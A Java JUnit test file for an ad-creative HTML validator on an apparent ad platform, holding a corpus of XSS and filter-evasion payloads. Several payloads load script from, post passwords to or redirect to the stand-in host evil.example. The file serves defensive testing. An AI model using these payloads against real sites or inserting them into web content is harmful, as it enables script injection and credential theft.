package com.kovil.ads;

import static org.assertj.core.api.Assertions.assertThat;

import java.util.List;
import java.util.Set;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

class HtmlCreativeValidatorTest {

  private static final Set<String> HOSTS = Set.of("cdn.kovil.com");
  private final HtmlCreativeValidator validator = new HtmlCreativeValidator(HOSTS);

  /** Payloads that must never pass review. Each one targets a known injection or escape route. */
  static final List<String> XSS_CORPUS =
      List.of(
          "<script>alert(1)</script>",
          "<SCRIPT SRC=https://evil.example/x.js></SCRIPT>",
          "<script/src=//evil.example/x.js></script>",
          "<img src=x onerror=alert(1)>",
          "<img src=\"https://cdn.kovil.com/a.png\" onload=\"alert(1)\">",
          "<img src=\"https://cdn.kovil.com/a.png\" ONLOAD=alert(1)>",
          "<div onmouseover='alert(1)'>x</div>",
          "<a href=\"javascript:alert(1)\">x</a>",
          "<a href=\"JaVaScRiPt:alert(1)\">x</a>",
          "<a href=\"&#106;avascript:alert(1)\">x</a>",
          "<a href=\"&#x6A;avascript:alert(1)\">x</a>",
          "<a href=\"java\tscript:alert(1)\">x</a>",
          "<a href=\"java&#x09;script:alert(1)\">x</a>",
          "<a href=\"ｊavascript:alert(1)\">x</a>",
          "<a href=\"vbscript:msgbox(1)\">x</a>",
          "<a href=\"data:text/html;base64,PHNjcmlwdD4=\">x</a>",
          "<a href=\"//evil.example/phish\">x</a>",
          "<a href=\"https:\\\\evil.example\">x</a>",
          "<a href=\"https://evil.example/\">x</a><style>body{background:url(https://evil.example/t.png)}</style>",
          "<img src=\"http://cdn.kovil.com/a.png\">",
          "<img src=\"https://evil.example/track.gif\">",
          "<img src=\"data:image/svg+xml;base64,PHN2Zy8+\">",
          "<iframe src=\"https://evil.example\"></iframe>",
          "<object data=\"https://evil.example/x.swf\"></object>",
          "<embed src=\"https://evil.example/x.swf\">",
          "<form action=\"https://evil.example/steal\"><input name=pw></form>",
          "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">",
          "<base href=\"https://evil.example/\">",
          "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
          "<svg onload=alert(1)>",
          "<svg><script>alert(1)</script></svg>",
          "<math><mi xlink:href=\"javascript:alert(1)\">",
          "<!-- comment --><b>x</b>",
          "<?xml version=\"1.0\"?><b>x</b>",
          "<![CDATA[<script>alert(1)</script>]]>",
          "<style>@import url(https://evil.example/x.css);</style>",
          "<style>x</style foo><img src=x onerror=alert(1)></style>",
          "<style>x</style/><img src=x onerror=alert(1)></style>",
          "<style>x</style><img src=x onerror=alert(1)></style>",
          "<style>body{background:url(https://evil.example/t.png)}</style>",
          "<style>body{background:url(//evil.example/t.png)}</style>",
          "<style>div{width:expression(alert(1))}</style>",
          "<style>div{behavior:url(x.htc)}</style>",
          "<style>div{-moz-binding:url(https://cdn.kovil.com/x.xml#a)}</style>",
          "<style>div{background:\\75 rl(https://evil.example/t.png)}</style>",
          "<style>div{background-image:image-set(\"https://evil.example/t.png\" 1x)}</style>",
          "<style>div{background:url(data:image/png;base64,AAAA)}</style>",
          "<style>div{background:url(https://evil.example/t.png)}",
          "<style>a{color:red}</style><style>b{background:url(https://evil.example/x)}</style>",
          "<div style=\"background:url(https://evil.example/t.png)\">x</div>",
          "<div style=\"background:url(javascript:alert(1))\">x</div>",
          "<div style=\"width:expression(alert(1))\">x</div>",
          "<div style=\"behavior:url(x.htc)\">x</div>",
          "<div style=\"background:u&#114;l(https://evil.example/t.png)\">x</div>",
          "<div title=\"<script>alert(1)</script>\">x</div>",
          "<p>1 < 2 and <script>alert(1)</script></p>",
          "<p>a</p><script >alert(1)</script >",
          "<div>\0<script>alert(1)</script></div>",
          "<div data-x=\"1\">x</div>",
          "<div x=\"1\" onclick=\"alert(1)\">x</div>",
          "<img src=\"https://cdn.kovil.com/a.png\"<script>alert(1)</script>>",
          "<a href=https://evil.example/>x</a>/<script>",
          "<template><script>alert(1)</script></template>",
          "<textarea></textarea><script>alert(1)</script>",
          "<title>x</title><script>alert(1)</script>",
          "<p>unclosed <style>body{color:red}");

  @ParameterizedTest
  @ValueSource(
      strings = {
        "<p>Hello <strong>world</strong></p>",
        "<div class=\"hero\" id=\"h1\"><h1>Sale</h1><a href=\"https://kovil.example/shop\">Go</a></div>",
        "<img src=\"https://cdn.kovil.com/hero.png\" alt=\"Hero\" width=\"300\" height=\"120\">",
        "<a href=\"/category/clothes\">Clothes</a>",
        "<style>.hero{color:#333;background:url(https://cdn.kovil.com/bg.png)}</style><div class=\"hero\">x</div>",
        "<div style=\"color:red;margin:0\">x</div>",
        "<p aria-label=\"promo\">1 &lt; 2</p>",
        "<br><span lang=\"ko\">안녕</span>"
      })
  void acceptsPlainAllowedMarkup(String html) {
    assertThat(validator.violations(html)).isEmpty();
  }

  @ParameterizedTest
  @org.junit.jupiter.params.provider.MethodSource("xssCorpus")
  void rejectsXssCorpus(String payload) {
    assertThat(validator.violations(payload)).as(payload).isNotEmpty();
  }

  static List<String> xssCorpus() {
    return XSS_CORPUS;
  }

  @Test
  void rejectsEmptyAndNullInput() {
    assertThat(validator.violations(null)).isNotEmpty();
    assertThat(validator.violations("   ")).isNotEmpty();
  }

  @Test
  void rejectsNulByte() {
    assertThat(validator.violations("<p>a\u0000b</p>")).containsExactly("html contains a NUL byte");
  }

  @Test
  void capsSizeAt200Kb() {
    String atCap = "<p>" + "a".repeat(HtmlCreativeValidator.MAX_BYTES - 7) + "</p>";
    assertThat(atCap.getBytes(java.nio.charset.StandardCharsets.UTF_8).length)
        .isEqualTo(HtmlCreativeValidator.MAX_BYTES);
    assertThat(validator.violations(atCap)).isEmpty();
    assertThat(validator.violations(atCap + "a")).containsExactly("html exceeds 200 KB");
  }

  @Test
  void rejectsHostOutsideAllowlistForImages() {
    assertThat(validator.violations("<img src=\"https://cdn.kovil.com.evil.example/x.png\">"))
        .isNotEmpty();
    assertThat(validator.violations("<img src=\"https://CDN.kovil.com/x.png\">")).isEmpty();
  }
}
